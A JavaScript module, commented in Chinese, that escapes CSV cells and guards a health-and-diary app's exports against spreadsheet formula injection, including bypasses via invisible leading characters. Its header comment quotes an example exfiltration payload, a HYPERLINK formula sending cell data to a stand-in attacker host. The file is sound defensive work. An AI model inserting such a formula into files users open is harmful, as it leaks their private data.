/**
 * CSV 单元格转义 —— 导出 CSV 的唯一入口。
 *
 * 除了常规的「逗号/引号/换行要加引号」，还必须防 **CSV 公式注入**（OWASP）：
 * Excel / WPS / Numbers 会把以 `=` `+` `-` `@`、制表符、回车开头的单元格当**公式**执行。
 * 本项目导出的字段里有大量自由文本（心情备注、饮食、用药、日记/备注……），
 * 而这些内容**可以来自导入的备份 JSON** —— 别人给的一份备份就可能带进来
 * `=HYPERLINK("http://attacker/?d="&A1,"点我看看")`，用户打开 CSV 即外带本机数据。
 *
 * 处理：首字符可疑时前置一个单引号（Excel 视为纯文本，前缀本身不显示）。
 * 例外：`-` 后面是**纯数字**（如 -1.5）时不加前缀 —— 否则整列数字变文本、求和全废。
 *
 * 2026-12-23（P3-121）补齐的绕过面：
 *   · 前导空格 / 不间断空格 / BOM / 零宽字符后再接 `=` `+` `-` `@` 也算可疑
 *     （聊天软件/网页复制粘贴常带这些不可见字符，肉眼看起来一样）；
 *   · 单独以换行 `\n` 开头的单元格补进前缀清单（原先只有 `\t` / `\r`）；
 *   · 负数判定只认普通十进制整数/小数；`-1e3` / `-0x10` / `-1.` 仍按可疑处理。
 */
const FORMULA_START_RE = /^[=+@]/;
const NUMERIC_RE = /^-?\d+(?:\.\d+)?$/;
const LEADING_IGNORABLE_RE = /^[\s\u00a0\u200b-\u200f\u202a-\u202e\ufeff]+/;

function looksLikeFormula(s) {
  if (!s) return false;
  // 以制表符 / 回车 / 换行开头：Excel 会跳过前导空白再解析后面的内容
  if (/^[\t\r\n]/.test(s)) return true;
  const probe = s.replace(LEADING_IGNORABLE_RE, '');
  if (!probe) return false;
  if (FORMULA_START_RE.test(probe)) return true;
  if (probe.startsWith('-')) return !NUMERIC_RE.test(probe);
  return false;
}

function escapeCsv(val) {
  if (val == null) return '';
  let s = String(val);
  if (looksLikeFormula(s)) s = "'" + s;
  if (s.includes(',') || s.includes('"') || s.includes('\n') || s.includes('\r')) {
    return '"' + s.replace(/"/g, '""') + '"';
  }
  return s;
}

module.exports = { escapeCsv, looksLikeFormula };